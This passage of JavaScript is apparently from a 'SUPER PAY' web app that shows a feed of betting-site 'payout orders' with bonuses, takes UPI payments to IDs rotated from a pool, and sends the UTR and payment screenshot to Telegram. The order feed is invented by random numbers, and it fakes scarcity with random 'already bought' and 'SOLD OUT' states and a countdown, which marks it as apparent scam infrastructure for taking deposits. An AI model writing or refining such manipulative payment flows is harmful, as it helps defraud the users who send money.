      if (payUploadLabel) payUploadLabel.innerHTML = `${iconMarkup("ic-check", "ico-sm")} ${escapeHtml(file.name.slice(0, 22))}`;
      const reader = new FileReader();
      reader.onload = (ev) => {
        if (payScreenshotPreview) {
          payScreenshotPreview.src = ev.target.result;
          payScreenshotPreview.classList.add("is-visible");
        }
      };
      reader.readAsDataURL(file);
    } else {
      if (payUploadLabel) payUploadLabel.innerHTML = `${iconMarkup("ic-camera", "ico-sm")} Upload Payment Screenshot`;
      if (payScreenshotPreview) {
        payScreenshotPreview.src = "";
        payScreenshotPreview.classList.remove("is-visible");
      }
    }
  });

  function getUpiPool() {
    const pool = Array.isArray(cfg.UPI_POOL) && cfg.UPI_POOL.length
      ? cfg.UPI_POOL
      : [MERCHANT_UPI_ID];
    return pool.map((u) => String(u || "").trim()).filter(Boolean);
  }

  function pickUpiForOrder(existingUpi = "") {
    if (existingUpi) return existingUpi;
    const pool = getUpiPool();
    if (!pool.length) return MERCHANT_UPI_ID;
    const key = STORAGE_KEYS.UPI_RR_INDEX || "superpay_upi_rr_idx_v1";
    let idx = 0;
    try {
      idx = Number(localStorage.getItem(key) || "0");
      if (!Number.isFinite(idx) || idx < 0) idx = 0;
    } catch (_) {}
    const chosen = pool[idx % pool.length];
    try {
      localStorage.setItem(key, String((idx + 1) % pool.length));
    } catch (_) {}
    return chosen;
  }

  function buildUpiIntent(upiId, amount) {
    const amt = Math.max(1, Number(amount || 0));
    const params = new URLSearchParams({
      pa: String(upiId || "").trim(),
      pn: "SUPER PAY",
      am: String(amt),
      cu: "INR",
    });
    return `upi://pay?${params.toString()}`;
  }

  function getStaticQrFallback(amtNum) {
    const pool = QR_BY_AMOUNT[amtNum] || QR_BY_AMOUNT[100];
    if (Array.isArray(pool) && pool.length) return pool[0];
    return typeof pool === "string" ? pool : "";
  }

  function generateRealQrPngDataUrl(upiId, amount) {
    const upiUri = buildUpiIntent(upiId, amount);
    if (typeof window.qrcode === "function") {
      try {
        const qr = window.qrcode(0, "M");
        qr.addData(upiUri);
        qr.make();

        const moduleCount = qr.getModuleCount();
        const cellSize = 8;
        const margin = 24;
        const size = moduleCount * cellSize + margin * 2;

        const canvas = document.createElement("canvas");
        canvas.width = size;
        canvas.height = size;
        const ctx = canvas.getContext("2d");
        if (ctx) {
          ctx.fillStyle = "#ffffff";
          ctx.fillRect(0, 0, size, size);
          ctx.fillStyle = "#0f172a";

          for (let r = 0; r < moduleCount; r++) {
            for (let c = 0; c < moduleCount; c++) {
              if (qr.isDark(r, c)) {
                ctx.fillRect(margin + c * cellSize, margin + r * cellSize, cellSize, cellSize);
              }
            }
          }
          return canvas.toDataURL("image/png");
        }
      } catch (_) {}
    }
    return getStaticQrFallback(amount);
  }

  function openPaymentModal(orderObj) {
    const payModal = document.getElementById("paymentModal");
    if (!payModal) return;
    const amtNum = Number(orderObj.amount);
    const bonusNum = Number(orderObj.bonus);
    const reqId = orderObj.reqId || genId("DP");
    const taskId = orderObj.taskId || genId("SP");
    const orderCode = orderObj.orderCode || taskId;

    const existingPending = (getActiveUser()?.history?.pending || []).find((p) => p.reqId === reqId);
    const chosenUpi = pickUpiForOrder(orderObj.upiId || existingPending?.upiId || "");
    const chosenQr = generateRealQrPngDataUrl(chosenUpi, amtNum);

    activePaymentOrder = {
      ...orderObj,
      amount: amtNum,
      bonus: bonusNum,
      reqId,
      taskId,
      orderCode,
      upiId: chosenUpi,
      qrUrl: chosenQr,
    };

    updateActiveUser((u) => {
      u.history = u.history || { success: [], pending: [], failed: [] };
      const idx = u.history.pending.findIndex((p) => p.reqId === reqId);
      if (idx === -1) {
        u.history.pending.unshift({
          reqId, taskId, orderCode, upiId: chosenUpi, qrUrl: chosenQr,
          amount: amtNum.toLocaleString("en-IN", { minimumFractionDigits: 2 }),
          amountNum: amtNum,
          bonus: bonusNum.toLocaleString("en-IN", { minimumFractionDigits: 2 }),
          bonusNum, source: orderObj.source, method: "UPI", utr: "", utrSubmitted: false,
          time: new Date().toLocaleString("en-IN", { dateStyle: "medium", timeStyle: "short" }) + " IST",
          status: "pending",
        });
      } else if (!u.history.pending[idx].upiId) {
        u.history.pending[idx].upiId = chosenUpi;
        u.history.pending[idx].qrUrl = chosenQr;
      }
    });

    const amtEl = document.getElementById("payAmountValue");
    const upiEl = document.getElementById("payUpiText");
    const qrEl = document.getElementById("payQrImage");
    const utrEl = document.getElementById("payUtrInput");
    const statusEl = document.getElementById("payStatusText");

    if (amtEl) amtEl.textContent = formatINR(amtNum);
    if (upiEl) upiEl.textContent = chosenUpi;
    if (qrEl) {
      const staticFallback = getStaticQrFallback(amtNum);
      qrEl.onerror = () => {
        qrEl.onerror = null;
        if (staticFallback) qrEl.src = staticFallback;
      };
      qrEl.src = chosenQr || staticFallback;
    }

    if (utrEl) utrEl.value = "";
    if (payScreenshotInput) payScreenshotInput.value = "";
    if (payUploadLabel) payUploadLabel.innerHTML = `${iconMarkup("ic-camera", "ico-sm")} Upload Payment Screenshot`;
    if (payScreenshotPreview) { payScreenshotPreview.src = ""; payScreenshotPreview.classList.remove("is-visible"); }
    if (statusEl) { statusEl.classList.remove("is-ok"); statusEl.textContent = ""; }
    payModal.hidden = false;
    pushUiHistory();

    if (payCountdownInterval) clearInterval(payCountdownInterval);
    let secsLeft = 15 * 60;
    const renderTimer = () => {
      const m = String(Math.floor(secsLeft / 60)).padStart(2, "0");
      const s = String(secsLeft % 60).padStart(2, "0");
      const timerEl = document.getElementById("payTimerText");
      if (timerEl) timerEl.textContent = `${m}:${s}`;
    };
    renderTimer();
    payCountdownInterval = setInterval(() => {
      secsLeft -= 1;
      if (secsLeft <= 0) {
        clearInterval(payCountdownInterval);
        const timerEl = document.getElementById("payTimerText");
        if (timerEl) timerEl.textContent = "00:00";
        if (statusEl) statusEl.textContent = "Session expired. Please go back and try again.";
        return;
      }
      renderTimer();
    }, 1000);
  }

  function closePaymentModal() {
    if (payCountdownInterval) clearInterval(payCountdownInterval);
    const payModal = document.getElementById("paymentModal");
    if (payModal) payModal.hidden = true;
    activePaymentOrder = null;
    if (activeUserMobile && document.getElementById("tabOrders")?.classList.contains("is-active")) renderOrderHistory();
  }

  document.getElementById("payCloseBtn")?.addEventListener("click", closePaymentModal);
  document.getElementById("payCopyUpiBtn")?.addEventListener("click", async () => {
    const btn = document.getElementById("payCopyUpiBtn");
    if (!btn) return;
    const upiToCopy = activePaymentOrder?.upiId || MERCHANT_UPI_ID;
    try { await navigator.clipboard.writeText(upiToCopy); } catch (_) {}
    btn.textContent = "Copied";
    setTimeout(() => (btn.textContent = "Copy"), 1500);
  });

  document.getElementById("payUtrForm")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const status = document.getElementById("payStatusText");
    const submitBtn = document.getElementById("paySubmitBtn");
    if (status) status.classList.remove("is-ok");
    if (!activePaymentOrder) return;
    const utr = (document.getElementById("payUtrInput")?.value || "").trim().replace(/\D/g, "");
    if (utr.length < 8) { if (status) status.textContent = "Please enter a valid UTR / UPI Ref No (at least 8 digits)."; return; }
    const screenshotFile = payScreenshotInput?.files && payScreenshotInput.files[0];
    if (!screenshotFile) { if (status) status.textContent = "Please upload your payment screenshot."; return; }
    const amtNum = Number(activePaymentOrder.amount);
    const bonusNum = Number(activePaymentOrder.bonus);
    const reqId = activePaymentOrder.reqId || genId("DP");
    const taskId = activePaymentOrder.taskId || genId("SP");
    const orderCode = activePaymentOrder.orderCode || taskId;
    const upiId = activePaymentOrder.upiId || MERCHANT_UPI_ID;
    const username = getActiveUser()?.username || "User";
    if (submitBtn) { submitBtn.disabled = true; submitBtn.textContent = "Submitting..."; }
    if (status) status.textContent = "Uploading screenshot to verification desk...";
    await sendDepositToTelegram(reqId, activeUserMobile, username, amtNum, utr, "UPI", screenshotFile, orderCode, upiId);
    updateActiveUser((u) => {
      u.history = u.history || { success: [], pending: [], failed: [] };
      const existingIdx = u.history.pending.findIndex((p) => p.reqId === reqId);
      const record = { reqId, taskId, orderCode, upiId, qrUrl: activePaymentOrder.qrUrl || "", amount: amtNum.toLocaleString("en-IN", { minimumFractionDigits: 2 }), amountNum: amtNum, bonus: bonusNum.toLocaleString("en-IN", { minimumFractionDigits: 2 }), bonusNum, source: activePaymentOrder.source, method: "UPI", utr, utrSubmitted: true, time: new Date().toLocaleString("en-IN", { dateStyle: "medium", timeStyle: "short" }) + " IST", status: "submitted" };
      if (existingIdx !== -1) u.history.pending[existingIdx] = record; else u.history.pending.unshift(record);
    });
    if (submitBtn) { submitBtn.disabled = false; submitBtn.textContent = "Submit UTR / Ref No"; }
    syncWalletUI(); closePaymentModal();
    activeOrderStatus = "pending"; syncSegmentButtons(); renderOrderHistory(); switchTab("tabOrders");
  });

  function randomAmountInRange(minAmt, maxAmt) {
    const low = Math.min(minAmt, maxAmt);
    const high = Math.max(minAmt, maxAmt);
    return Math.floor(Math.random() * (high - low + 1)) + low;
  }

  function pickTierAmount(tier = activePriceTier) {
    if (tier === "high") {
      return randomAmountInRange(
        Math.min(ORDER_LOW_MAX + 1, ORDER_MAX_AMOUNT),
        ORDER_MAX_AMOUNT
      );
    }

    const r = Math.random();
    if (r < 0.70) {
      return randomAmountInRange(300, Math.min(800, ORDER_MAX_AMOUNT));
    }

    if (tier === "low") {
      return randomAmountInRange(ORDER_MIN_AMOUNT, ORDER_LOW_MAX);
    }

    if (r < 0.80) {
      return randomAmountInRange(ORDER_MIN_AMOUNT, 299);
    }
    return randomAmountInRange(801, ORDER_MAX_AMOUNT);
  }

  function randomIntervalSec() {
    const minS = Math.max(1, Math.min(ORDER_MIN_SEC, ORDER_MAX_SEC));
    const maxS = Math.max(minS, ORDER_MAX_SEC);
    return Math.floor(Math.random() * (maxS - minS + 1)) + minS;
  }

  function randomOrderOpenDelayMs() {
    const low = Math.min(ORDER_OPEN_DELAY_MIN_MS, ORDER_OPEN_DELAY_MAX_MS);
    const high = Math.max(ORDER_OPEN_DELAY_MIN_MS, ORDER_OPEN_DELAY_MAX_MS);
    return low + Math.floor(Math.random() * (high - low + 1));
  }

  function shouldTriggerAlreadyBought() {
    const minC = Math.max(0, Math.min(ALREADY_BOUGHT_CHANCE_MIN, ALREADY_BOUGHT_CHANCE_MAX));
    const maxC = Math.min(1, Math.max(minC, ALREADY_BOUGHT_CHANCE_MAX));
    const chance = minC + Math.random() * (maxC - minC);
    return Math.random() < chance;
  }

  function randomBuyDelayMs() {
    return 2000 + Math.floor(Math.random() * 1001); // 2-3 sec
  }

  function showFeedNotice(msg) {
    const listEl = document.getElementById("ordersList");
    if (!listEl) return;
    let notice = document.getElementById("orderBuyNotice");
    if (!notice) {
      notice = document.createElement("div");
      notice.id = "orderBuyNotice";
      notice.className = "alert-danger";
      notice.style.marginBottom = "4px";
      listEl.parentNode?.insertBefore(notice, listEl);
    }
    notice.innerHTML = `${iconMarkup("ic-alert", "ico")}<span>${escapeHtml(msg)}</span>`;
    notice.hidden = false;
    clearTimeout(notice._hideTimer);
    notice._hideTimer = setTimeout(() => {
      notice.hidden = true;
    }, 3200);
  }

  function makeOrder(slotKey, intervalSec, entering = false, tier = activePriceTier) {
    const amount = pickTierAmount(tier);
    const bonus = Math.max(25, Math.round(amount * 0.25));
    const source = providers[Math.floor(Math.random() * providers.length)];
    return { slotKey, intervalSec, amount, bonus, source, orderCode: genId("SP"), state: "active", busy: false, entering };
  }

  function triggerAlreadyBoughtCycle(slotKey) {
    const idx = ordersFeed.findIndex((o) => o.slotKey === slotKey);
    if (idx === -1) return;
    const current = ordersFeed[idx];
    if (current.busy) return;

    clearSlotTimer(slotKey);
    current.busy = true;
    current.state = "sold";
    updateSingleCard(current);

    showFeedNotice("Order already buy ho chuka hai — kripya dusra order buy karein.");

    const waitMs = randomBuyDelayMs();
    const t1 = setTimeout(() => {
      const slotNow = ordersFeed.find((o) => o.slotKey === slotKey);
      if (!slotNow) return;
      slotNow.state = "exiting";
      updateSingleCard(slotNow);

      const t2 = setTimeout(() => {
        const nextSec = randomIntervalSec();
        const freshOrder = makeOrder(slotKey, nextSec, true, activePriceTier);
        const iNow = ordersFeed.findIndex((o) => o.slotKey === slotKey);
        if (iNow !== -1) {
          ordersFeed[iNow] = freshOrder;
          updateSingleCard(freshOrder);
        }
        scheduleSlotCycle(slotKey);
      }, 400);
      slotTimers.set(slotKey, t2);
    }, waitMs);

    slotTimers.set(slotKey, t1);
  }

  function createOrderCardElement(slotKey, idx) {
    const card = document.createElement("article");
    card.className = "order-card"; card.dataset.slotKey = String(slotKey);
    card.style.setProperty("--wiggle-delay", `${((idx % 6) * 0.45).toFixed(2)}s`);
    card.innerHTML = `<div><div class="order-amount"></div><span class="bonus-pill"></span><div class="order-source"><span>Payout Requests From</span><span class="source-tag"></span></div></div><button type="button" class="pay-btn"></button>`;
    card.querySelector(".pay-btn").addEventListener("click", (e) => {
      const btn = e.currentTarget;
      const current = ordersFeed.find((o) => o.slotKey === slotKey);
      if (!current || current.state !== "active" || current.busy) return;
      if (shouldTriggerAlreadyBought()) {
        triggerAlreadyBoughtCycle(slotKey);
        return;
      }

      clearSlotTimer(slotKey);
      current.busy = true;
      btn.disabled = true;
      btn.innerHTML = `${iconMarkup("ic-clock", "ico-sm")} PROCESSING...`;

      const snapshot = {
        taskId: current.orderCode,
        orderCode: current.orderCode,
        amount: current.amount,
        bonus: current.bonus,
        source: current.source,
      };

      const holdMs = randomOrderOpenDelayMs();
      const tHold = setTimeout(() => {
        const slotNow = ordersFeed.find((o) => o.slotKey === slotKey);
        if (slotNow) {
          slotNow.busy = false;
          updateSingleCard(slotNow);
          scheduleSlotCycle(slotKey);
        }
        openPaymentModal(snapshot);
      }, holdMs);

      slotTimers.set(slotKey, tHold);
    });
    return card;
  }

  function syncCardVisual(card, order, idx) {
    const isSold = order.state === "sold", isExiting = order.state === "exiting";
    card.style.setProperty("--wiggle-delay", `${((idx % 6) * 0.45).toFixed(2)}s`);
    card.querySelector(".order-amount").textContent = `₹${order.amount.toLocaleString("en-IN")}`;
    card.querySelector(".bonus-pill").innerHTML = `${iconMarkup("ic-gift", "ico-sm")} +₹${order.bonus.toLocaleString("en-IN")} bonus`;
    card.querySelector(".source-tag").textContent = order.source;
    const btn = card.querySelector(".pay-btn");
    btn.disabled = isSold || isExiting || order.busy;
    btn.classList.toggle("is-sold", isSold || isExiting);
    btn.innerHTML = isSold
      ? `${iconMarkup("ic-ban", "ico-sm")} SOLD OUT`
      : order.busy
        ? `${iconMarkup("ic-clock", "ico-sm")} PROCESSING...`
        : `${iconMarkup("ic-card", "ico-sm")} PAY ORDER`;
    card.classList.remove("is-wiggle", "is-slide-in", "is-slide-out", "is-sold-line");
    if (isExiting) card.classList.add("is-slide-out");
    else if (isSold) card.classList.add("is-sold-line");
    else if (order.entering) { void card.offsetWidth; card.classList.add("is-slide-in"); order.entering = false; }
    else card.classList.add("is-wiggle");
  }

  function renderOrders(reorder = false) {
    const listEl = document.getElementById("ordersList");
    if (!listEl) return;
    const displayList = reorder ? [...ordersFeed].sort((a, b) => (sortAsc ? a.amount - b.amount : b.amount - a.amount)) : ordersFeed;
    if (reorder) ordersFeed = displayList;
    const existingMap = new Map();
    listEl.querySelectorAll(".order-card").forEach((el) => existingMap.set(el.dataset.slotKey, el));
    ordersFeed.forEach((order, idx) => {
      const key = String(order.slotKey);
      let card = existingMap.get(key);
      if (!card) { card = createOrderCardElement(order.slotKey, idx); listEl.appendChild(card); }
      else if (reorder) listEl.appendChild(card);
      syncCardVisual(card, order, idx);
    });
  }

  function updateSingleCard(order) { const card = document.getElementById("ordersList")?.querySelector(`.order-card[data-slot-key="${order.slotKey}"]`); const idx = ordersFeed.findIndex((o) => o.slotKey === order.slotKey); if (card && idx !== -1) syncCardVisual(card, order, idx); }
  function clearSlotTimer(slotKey) { const t = slotTimers.get(slotKey); if (t) { clearTimeout(t); slotTimers.delete(slotKey); } }
  function stopFeedTimers() { slotTimers.forEach((id) => clearTimeout(id)); slotTimers.clear(); ordersFeed.forEach((o) => { o.busy = false; o.state = "active"; o.entering = false; }); }

  function scheduleSlotCycle(slotKey) {
    const scheduleNext = (delayMs) => { clearSlotTimer(slotKey); slotTimers.set(slotKey, setTimeout(run, delayMs)); };
    const run = () => {
      const slotIndex = ordersFeed.findIndex((o) => o.slotKey === slotKey);
      if (slotIndex === -1) return;
      const current = ordersFeed[slotIndex];
      if (!dashboardView?.classList.contains("is-active") || !document.getElementById("tabHome")?.classList.contains("is-active")) { scheduleNext(randomIntervalSec() * 1000); return; }
      if (current.busy) { scheduleNext(600); return; }
      current.busy = true; current.state = "sold"; updateSingleCard(current);
      const t1 = setTimeout(() => {
        current.state = "exiting"; updateSingleCard(current);
        const t2 = setTimeout(() => {
          const nextSec = randomIntervalSec();
          const newOrder = makeOrder(slotKey, nextSec, true, activePriceTier);
          const idxNow = ordersFeed.findIndex((o) => o.slotKey === slotKey);
          if (idxNow !== -1) { ordersFeed[idxNow] = newOrder; updateSingleCard(newOrder); }
          scheduleNext(nextSec * 1000);
        }, 400);
        slotTimers.set(slotKey, t2);
      }, 650);
      slotTimers.set(slotKey, t1);
    };
    scheduleNext(randomIntervalSec() * 1000);
  }

  function setPriceTier(tier) {
    activePriceTier = ["all", "low", "high"].includes(tier) ? tier : "all";
    document.querySelectorAll(".tier-btn").forEach((btn) => btn.classList.toggle("is-active", btn.dataset.priceTier === activePriceTier));
    const subEl = document.getElementById("tierBannerSub");
    if (subEl) subEl.textContent = "Instant Add Amount + Bonus • Payouts from 1Win, Stake, Parimatch, 4Rabet, 1xBet, MelBet, Betway, Dafabet, BC.Game, Mostbet";
    ordersFeed = slotIntervals.map((_, idx) => makeOrder(idx + 1, randomIntervalSec(), true, activePriceTier));
    startSlideFeed();
  }

  function startSlideFeed() {
    stopFeedTimers();
    if (!ordersFeed.length) ordersFeed = slotIntervals.map((_, idx) => makeOrder(idx + 1, randomIntervalSec(), false, activePriceTier));
    renderOrders(true);
    ordersFeed.forEach((o) => scheduleSlotCycle(o.slotKey));
  }

  function syncWalletUI() {
    const user = getActiveUser();
    const bal = Number(user?.balance || 0);
    const comm = Number(user?.commission || 0);
    const formatted = formatINR(bal);
    const setTxt = (id, v) => { const el = document.getElementById(id); if (el) el.textContent = v; };
    setTxt("walletBalance", formatted);
    setTxt("statWallet", formatted);
    setTxt("statCommission", formatINR(comm));
    setTxt("withdrawBalanceAmt", formatted);
    const hintText = `${iconMarkup("ic-info", "ico-sm")} Max available: ${formatted} (Min ₹${MIN_WITHDRAW_AMOUNT}, only ${MIN_WITHDRAW_AMOUNT}, ${MIN_WITHDRAW_AMOUNT + WITHDRAW_MULTIPLE}, ${MIN_WITHDRAW_AMOUNT + WITHDRAW_MULTIPLE * 2}...)`;
    const bankHint = document.getElementById("bankMaxHint");
    const upiHint = document.getElementById("upiMaxHint");
    if (bankHint) bankHint.innerHTML = hintText;
    if (upiHint) upiHint.innerHTML = hintText;
  }

  function showAuthPage(pageId) {
    stopFeedTimers();
    authView?.classList.add("is-active");
    dashboardView?.classList.remove("is-active");
    Object.entries(authPages).forEach(([id, el]) => el?.classList.toggle("is-active", id === pageId));
    if (pageId === "loginPage") fillLoginFromSavedCreds();
  }

  function openDashboard(mobile) {
    const user = loadUsers()[mobile];
    if (!user || user.disabled) {
      setSession(null);
      const loginStatus = document.getElementById("loginStatus");
      if (user?.disabled && loginStatus) loginStatus.textContent = "Your account has been disabled by admin.";
      showAuthPage("loginPage");
      return;
    }
    activeUserMobile = mobile; setSession(mobile); phoneRevealed = false;
    const uEl = document.getElementById("profileUsername");
    const pEl = document.getElementById("profilePhoneText");
    if (uEl) uEl.textContent = user.username;
    if (pEl) pEl.textContent = "······" + mobile.slice(-4);
    syncWalletUI(); authView?.classList.remove("is-active"); dashboardView?.classList.add("is-active");
    setWithdrawMethod("bank");
    if (supportMsgs) supportMsgs.innerHTML = "";
    renderOrderHistory(); renderWithdrawalHistory(); hydrateWithdrawalTicker(); switchTab("tabHome"); setPriceTier(activePriceTier);
    pushUiHistory(true);
  }

  function renderWithdrawalTab(container) {
    const requests = getActiveUser()?.withdrawals || [];
    const titleEl = document.getElementById("ordersSectionTitle");
    if (titleEl) titleEl.textContent = requests.length ? `WITHDRAW REQUESTS (${requests.length})` : "WITHDRAW REQUESTS";
    if (!requests.length) { container.innerHTML = `<div class="empty-card"><div class="empty-icon">${iconMarkup("ic-inbox", "ico-lg")}</div><h3>No withdrawal requests yet</h3><p>Submit a withdrawal request from Profile → Request Withdrawal.</p></div>`; return; }
    container.innerHTML = `<div class="orders-list">${requests.map((r) => {
      const st = r.status || "pending";
      const cls = st === "success" ? "is-approved" : st === "failed" ? "is-rejected" : "";
      const txt = st === "success" ? `${iconMarkup("ic-check", "ico-sm")} SUCCESS` : st === "failed" ? `${iconMarkup("ic-x", "ico-sm")} FAILED` : `${iconMarkup("ic-clock", "ico-sm")} PENDING`;
      return `<article class="history-card"><div class="history-top"><div class="history-amount">₹${escapeHtml(r.amount)}</div><span class="status-pill ${cls}">${txt}</span></div><div class="history-meta">${escapeHtml(r.method)} • ${escapeHtml(r.detail)}</div><div class="history-meta">${iconMarkup("ic-clock", "ico-sm")} ${escapeHtml(r.time)}</div>${r.reqId ? `<div class="task-row"><span>Request ID:</span><span class="task-id">${escapeHtml(r.reqId)}</span><button type="button" class="copy-btn" data-copy-id="${escapeHtml(r.reqId)}">${iconMarkup("ic-copy", "ico-sm")} Copy</button></div>` : ""}</article>`;
    }).join("")}</div>`;
    container.querySelectorAll(".copy-btn").forEach((btn) => btn.addEventListener("click", async () => { try { await navigator.clipboard.writeText(btn.dataset.copyId); } catch (_) {} const prev = btn.innerHTML; btn.innerHTML = `${iconMarkup("ic-check", "ico-sm")} Copied`; setTimeout(() => (btn.innerHTML = prev), 1400); }));
  }

  function renderOrderHistory() {
    const rawHistory = getActiveUser()?.history || { success: [], pending: [], failed: [] };
    const historyData = { success: (rawHistory.success || []).map((it) => normalizeHistoryRecord(it, "success")), pending: rawHistory.pending || [], failed: (rawHistory.failed || []).map((it) => normalizeHistoryRecord(it, "failed")) };
    const titleEl = document.getElementById("ordersSectionTitle"); const container = document.getElementById("ordersHistoryContainer");
    if (!container) return;
    if (activeOrderStatus === "withdraw") { renderWithdrawalTab(container); return; }
    const items = historyData[activeOrderStatus] || [];
    const tabMeta = { success: { title: "SUCCESS ORDERS", emptyTitle: "No approved orders found", emptyDesc: "Your approved orders will appear here." }, pending: { title: "PENDING ORDERS", emptyTitle: "No pending orders found", emptyDesc: "Claimed orders awaiting verification appear here." }, failed: { title: "FAILED ORDERS", emptyTitle: "No rejected or cancelled orders found", emptyDesc: "Your rejected or cancelled orders will appear here." } };
    const meta = tabMeta[activeOrderStatus] || tabMeta.pending;
    if (titleEl) titleEl.textContent = items.length ? `${meta.title} (${items.length})` : meta.title;
    if (!items.length) { container.innerHTML = `<div class="empty-card"><div class="empty-icon">${iconMarkup("ic-inbox", "ico-lg")}</div><h3>${meta.emptyTitle}</h3><p>${meta.emptyDesc}</p></div>`; return; }
    const isPendingTab = activeOrderStatus === "pending";
    container.innerHTML = `<div class="orders-list">${items.map((item) => {
      const effectiveStatus = activeOrderStatus === "failed" ? "failed" : activeOrderStatus === "success" ? "success" : (item.status === "failed" || item.status === "success" ? item.status : "pending");
      const isSuccess = effectiveStatus === "success", isFailed = effectiveStatus === "failed";
      const pillText = isSuccess ? `${iconMarkup("ic-check", "ico-sm")} SUCCESS` : isFailed ? `${iconMarkup("ic-x", "ico-sm")} FAILED` : `${iconMarkup("ic-clock", "ico-sm")} PENDING`;
      const pillClass = isSuccess ? "is-approved" : isFailed ? "is-rejected" : "";
      const isSubmitted = item.status === "submitted" || Boolean(item.utrSubmitted) || Boolean(item.utr);
      const showPendingActions = isPendingTab && effectiveStatus === "pending" && !isSubmitted;
      const code = item.orderCode || item.taskId || "";
      return `<article class="history-card"><div class="history-top"><div class="history-amount">₹${escapeHtml(item.amount)}</div><span class="status-pill ${pillClass}">${pillText}</span></div><div><span class="bonus-pill" style="margin-bottom:0;">${iconMarkup("ic-gift", "ico-sm")} +₹${escapeHtml(item.bonus)} bonus</span></div><div class="order-source"><span>Payout Requests From</span><span class="source-tag">${escapeHtml(item.source)}</span></div>${item.utr ? `<div class="history-meta">UTR: <strong>${escapeHtml(item.utr)}</strong>${item.method ? ` • ${escapeHtml(item.method)}` : ""}</div>` : ""}<div class="history-meta">${iconMarkup("ic-clock", "ico-sm")} ${escapeHtml(item.time)}</div><div class="task-row"><span>Order Code:</span><span class="task-id">${escapeHtml(code)}</span><button type="button" class="copy-btn" data-copy-id="${escapeHtml(code)}">${iconMarkup("ic-copy", "ico-sm")} Copy</button></div>${showPendingActions ? `<div style="display:flex;gap:10px;margin-top:6px;"><button type="button" class="pay-btn" style="flex:1;padding:10px;font-size:12px;" data-pay-again="${escapeHtml(item.reqId)}">${iconMarkup("ic-card", "ico-sm")} Pay Again</button><button type="button" class="pay-btn" style="flex:1;padding:10px;font-size:12px;background:#b91c1c;color:#fff;" data-cancel-order="${escapeHtml(item.reqId)}">${iconMarkup("ic-x", "ico-sm")} Cancel</button></div>` : ""}</article>`;
    }).join("")}</div>`;
    container.querySelectorAll(".copy-btn").forEach((btn) => btn.addEventListener("click", async () => { try { await navigator.clipboard.writeText(btn.dataset.copyId); } catch (_) {} const prev = btn.innerHTML; btn.innerHTML = `${iconMarkup("ic-check", "ico-sm")} Copied`; setTimeout(() => (btn.innerHTML = prev), 1400); }));
    if (isPendingTab) {
      container.querySelectorAll("[data-pay-again]").forEach((btn) => btn.addEventListener("click", () => {
        const item = (historyData.pending || []).find((p) => p.reqId === btn.dataset.payAgain);
        if (item && item.status === "pending" && !item.utrSubmitted && !item.utr) {
          openPaymentModal({
            reqId: item.reqId,
            taskId: item.taskId,
            orderCode: item.orderCode || item.taskId,
            upiId: item.upiId || "",
            qrUrl: item.qrUrl || "",
            amount: item.amountNum || parseMoneyNum(item.amount),
            bonus: item.bonusNum || parseMoneyNum(item.bonus),
            source: item.source,
          });
        }
      }));
      container.querySelectorAll("[data-cancel-order]").forEach((btn) => btn.addEventListener("click", () => { const reqId = btn.dataset.cancelOrder; updateActiveUser((u) => { u.history = u.history || { success: [], pending: [], failed: [] }; const idx = u.history.pending.findIndex((p) => p.reqId === reqId && p.status === "pending" && !p.utrSubmitted && !p.utr); if (idx !== -1) { const [removed] = u.history.pending.splice(idx, 1); removed.resolvedAt = new Date().toLocaleString("en-IN"); removed.status = "failed"; removed.utrSubmitted = false; u.history.failed.unshift(removed); } }); syncWalletUI(); renderOrderHistory(); }));
    }
  }

  function syncSegmentButtons() { document.querySelectorAll(".seg-btn").forEach((btn) => btn.classList.toggle("is-active", btn.dataset.orderStatus === activeOrderStatus)); }

  function switchTab(tabId) {
    activeTabId = tabId;
    const isProfileRelated = tabId === "tabProfile" || PROFILE_SUBPAGES.includes(tabId);
    document.querySelectorAll(".nav-btn").forEach((b) => { const target = b.dataset.tab; b.classList.toggle("is-active", target === tabId || (target === "tabProfile" && isProfileRelated)); });
    document.querySelectorAll(".dash-tab").forEach((tab) => tab.classList.toggle("is-active", tab.id === tabId));
    if (tabId === "tabHome") renderOrders(false);
    if (tabId === "tabOrders") renderOrderHistory();
    if (tabId === "pageHistory") renderWithdrawalHistory();
    if (tabId === "pageWithdraw") { syncWalletUI(); setWithdrawMethod("bank"); }
    window.scrollTo({ top: 0, behavior: "smooth" });
    pushUiHistory();
  }

  function animateTabSlide(tabId, direction) {
    const el = document.getElementById(tabId);
    if (!el) return;
    el.classList.remove("is-sliding-in-left", "is-sliding-in-right");
    void el.offsetWidth;
    const cls = direction === "left" ? "is-sliding-in-left" : "is-sliding-in-right";
    el.classList.add(cls);
    setTimeout(() => el.classList.remove(cls), 390);
  }

  function setupTabSwipeNavigation() {
    const contentEl = document.querySelector(".dash-content");
    if (!contentEl) return;

    let startX = 0;
    let startY = 0;
    let tracking = false;

    const getCurrentTabId = () => {
      const activeEl = document.querySelector(".dash-tab.is-active");
      return activeEl ? activeEl.id : activeTabId;
    };

    contentEl.addEventListener("touchstart", (e) => {
      if (!dashboardView?.classList.contains("is-active") || e.touches.length !== 1) { tracking = false; return; }
      const target = e.target;
      if (target && target.closest("#paymentModal:not([hidden]), #supportModal:not([hidden]), #tgPopupModal:not([hidden]), .ticker, input, textarea, select, button")) { tracking = false; return; }
      const t = e.touches[0];
      startX = t.clientX; startY = t.clientY; tracking = true;
    }, { passive: true });

    contentEl.addEventListener("touchcancel", () => { tracking = false; }, { passive: true });

    contentEl.addEventListener("touchend", (e) => {
      if (!tracking) return;
      tracking = false;
      const t = e.changedTouches && e.changedTouches[0];
      if (!t) return;
      const dx = t.clientX - startX;
      const dy = t.clientY - startY;
      if (Math.abs(dx) < 50 || Math.abs(dx) <= Math.abs(dy) * 1.15) return;
      const currentId = getCurrentTabId();
      const currentIdx = SWIPE_TABS.indexOf(currentId);
      if (currentIdx === -1) return;
      const direction = dx < 0 ? "left" : "right";
      const nextIdx = direction === "left" ? currentIdx + 1 : currentIdx - 1;
      if (nextIdx >= 0 && nextIdx < SWIPE_TABS.length) {
        const nextTab = SWIPE_TABS[nextIdx];
        switchTab(nextTab);
        animateTabSlide(nextTab, direction);
      }
    }, { passive: true });
  }

  function renderWithdrawalHistory() {
    const requests = getActiveUser()?.withdrawals || [];
    const box = document.getElementById("withdrawalHistoryList");
    if (!box) return;
    if (!requests.length) { box.innerHTML = `<div class="empty-card"><div class="empty-icon">${iconMarkup("ic-inbox", "ico-lg")}</div><h3>No withdrawal requests yet</h3><p>Your withdrawal history will appear here.</p></div>`; return; }
